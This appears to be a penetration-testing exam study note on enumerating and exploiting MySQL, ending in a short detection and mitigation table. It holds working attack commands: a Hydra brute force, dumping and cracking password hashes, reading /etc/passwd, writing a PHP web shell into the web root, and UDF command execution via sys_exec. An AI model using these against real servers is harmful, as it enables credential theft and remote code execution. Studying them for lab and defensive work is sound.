# 11 — MySQL Enumeration
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ ENUM_HUB]]

> [!TLDR]
> **WHEN:** Port 3306 (MySQL/MariaDB) is open.
>
> **FLOW:** CONNECT → ENUM DBS/TABLES → DUMP DATA → CHECK FILE PRIVS
>
> **PRIMARY CHECKS:** `mysql -u root`, `show databases`, `secure_file_priv`, `UDF`
>
> **GOAL:** Extract sensitive data (credentials, PII), escalate privileges via UDFs, or write web shells if file permissions allow.

---

## 🎯 OBJECTIVE

Interact with the MySQL database to enumerate schemas, extract user credentials (often hashed), and leverage misconfigurations like `secure_file_priv` to read/write system files or execute code via User Defined Functions (UDFs).

---

# 🔎 01 — DISCOVERY

## Automated

```bash
# Nmap Service & Script Scan
nmap -p 3306 --script mysql-info,mysql-empty-password,mysql-users,mysql-databases 172.16.5.25 -oA mysql_enum

# Hydra Brute Force (if needed)
hydra -l root -P /usr/share/seclists/Passwords/darkweb2017-top1000.txt mysql://172.16.5.25
```

## Manual

### Connection Test

```bash
# Default Root Login (No Password)
mysql -u root -h 172.16.5.25

# With Password
mysql -u root -pKlmcargo2 -h 172.16.5.25

# Bypass SSL Errors (Common in HTB/Labs)
mysql -u user -ppass -h 172.16.5.25 --ssl=0
```

> [!CHECK]  
> **Look for:**
> - `Access denied` (Wrong creds).
> - `Welcome to the MariaDB monitor` (Successful login).
> - Version info (e.g., `8.0.27`).
> - Empty password for `root`.

---

# 🧭 02 — DECISION TREE

```text
                     MYSQL PORT OPEN
                          │
                          ▼
                 Valid Creds?
                    │           │
                   YES          NO
                    │           │
                    ▼           ▼
              Connect       Brute Force/Spray
              (mysql cli)     │
                    │         FAIL
                    ▼           │
              List DBs        Check Web Configs
              (show dbs)      (wp-config.php)
                    │           │
                    ▼           ▼
              Select DB       Try Default Creds
              (use db)        (root:root, admin:admin)
                    │           │
                    ▼           ▼
              List Tables     Move On
              (show tables)
                    │
                    ▼
              Dump Data
              (select *)
                    │
                    ▼
              Check File Privs
              (secure_file_priv)
                    │
                   YES
                    │
                    ▼
              Write Web Shell / Read /etc/passwd
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — Database & Data Extraction

> [!WHEN]  
> You have valid credentials.

### CHECK

```sql
-- List all databases
SHOW DATABASES;

-- Use a specific database
USE wordpress;

-- List tables
SHOW TABLES;

-- Describe table structure
DESCRIBE wp_users;
```

### EXPLOIT

```sql
-- Dump all users and passwords
SELECT user_login, user_pass FROM wp_users;

-- Dump specific column
SELECT email FROM customers WHERE name = 'Otto Lang';
```

### VERIFY

Check if passwords are hashed (MD5, bcrypt) or plaintext.

---

## Attack Vector 2 — Credential Hash Cracking

> [!WHEN]  
> You extracted password hashes from `mysql.user` or application tables.

### CHECK

```sql
-- Get MySQL user hashes
SELECT user, host, authentication_string FROM mysql.user;
```

### EXPLOIT

```bash
# Identify hash type (e.g., MySQL4.1+ is SHA1-based)
# Format: *E6CC90B878B948C35E92B003C792C46C58C4AF40

# Crack with Hashcat (Mode 300 for MySQL4.1+)
hashcat -m 300 hashes.txt /usr/share/wordlists/rockyou.txt
```

### NEXT

Use cracked credentials for SSH or other services.

---

## Attack Vector 3 — File Read/Write (`secure_file_priv`)

> [!WHEN]  
> You have `FILE` privilege and `secure_file_priv` is empty or set to a writable directory.

### CHECK

```sql
-- Check secure_file_priv setting
SHOW VARIABLES LIKE "secure_file_priv";

-- NULL = Disabled
-- /var/lib/mysql-files/ = Restricted to this dir
-- Empty ("") = Enabled everywhere (DANGEROUS)
```

### EXPLOIT (Read)

```sql
-- Read /etc/passwd
SELECT LOAD_FILE('/etc/passwd');
```

### EXPLOIT (Write Web Shell)

```sql
-- Write PHP shell to web root
SELECT "<?php system($_GET['cmd']); ?>" INTO OUTFILE '/var/www/html/shell.php';
```

### VERIFY

```bash
curl http://172.16.5.25/shell.php?cmd=id
```

> [!WARNING]  
> `INTO OUTFILE` cannot overwrite existing files. Use `INTO DUMPFILE` for binary files or if you need to bypass some checks.

---

## Attack Vector 4 — UDF Privilege Escalation (Linux)

> [!WHEN]  
> You have `FILE` privilege and can upload shared objects (`.so`).

### EXPLOIT

```sql
-- Create a table to hold the binary
CREATE TABLE npn(line blob);

-- Insert the compiled UDF (lib_mysqludf_sys.so)
INSERT INTO npn VALUES(load_file('/tmp/lib_mysqludf_sys.so'));

-- Export to plugin directory
SELECT * FROM npn INTO DUMPFILE '/usr/lib/mysql/plugin/lib_mysqludf_sys.so';

-- Create function
CREATE FUNCTION sys_exec RETURNS INTEGER SONAME 'lib_mysqludf_sys.so';

-- Execute Command
SELECT sys_exec('whoami > /tmp/out.txt');
```

> [!WARNING]  
> Requires knowing the plugin directory (`SHOW VARIABLES LIKE 'plugin_dir';`) and having a compatible `.so` file.

---

# 🧪 04 — VERIFICATION

After exploitation:

```sql
-- Verify data extraction
SELECT COUNT(*) FROM wp_users;

-- Verify file write
SELECT LOAD_FILE('/var/www/html/shell.php');
```

> [!SUCCESS]  
> You have extracted sensitive data or gained code execution.

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> Remove uploaded files and dropped functions.

```sql
-- Drop function
DROP FUNCTION sys_exec;

-- Delete table
DROP TABLE npn;

-- Remove web shell
-- Via shell: rm /var/www/html/shell.php
```

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
MYSQL ENUMERATION
│
├── Connect (mysql cli)
├── Enum DBs/Tables (SHOW)
├── Dump Data (SELECT)
├── Check secure_file_priv
├── Read/Write Files (LOAD_FILE/INTO OUTFILE)
└── UDF Escalation (If FILE priv + Plugin Dir)
```

---

# ⚡ 07 — QUICK REFERENCE

|Goal|Command|
|---|---|
|Connect|`mysql -u root -h 172.16.5.25 --ssl=0`|
|List DBs|`SHOW DATABASES;`|
|List Tables|`SHOW TABLES;`|
|Dump Users|`SELECT user, pass FROM mysql.user;`|
|Check File Priv|`SHOW VARIABLES LIKE "secure_file_priv";`|
|Read File|`SELECT LOAD_FILE('/etc/passwd');`|
|Write File|`SELECT 'code' INTO OUTFILE '/var/www/shell.php';`|
|Plugin Dir|`SHOW VARIABLES LIKE 'plugin_dir';`|

---

# 🛡️ 08 — DEFENSIVE NOTES

|Attack Vector|Detection|Mitigation|
|---|---|---|
|Brute Force|Failed login logs|Strong passwords; Fail2ban|
|Data Theft|Large SELECT queries|Least Privilege; Encryption at rest|
|File Write|Unexpected files in web root|Set `secure_file_priv` to NULL|
|UDF Escalation|New .so files in plugin dir|Restrict FILE privilege; WORM plugin dir|

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **MySQL is often the crown jewel of web apps.** It holds the keys (passwords) to the kingdom. Even if you can't get a shell, the hashes inside are usually enough to pivot to SSH or Admin panels.

> [!TLDR]  
> **1. Connect → 2. Enum DBs → 3. Dump Hashes → 4. Check File Privs → 5. Write Shell/Escalate.**

---

Next: **12_Oracle**?

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ ENUM_HUB]]  ·  Manual home → [[README]]

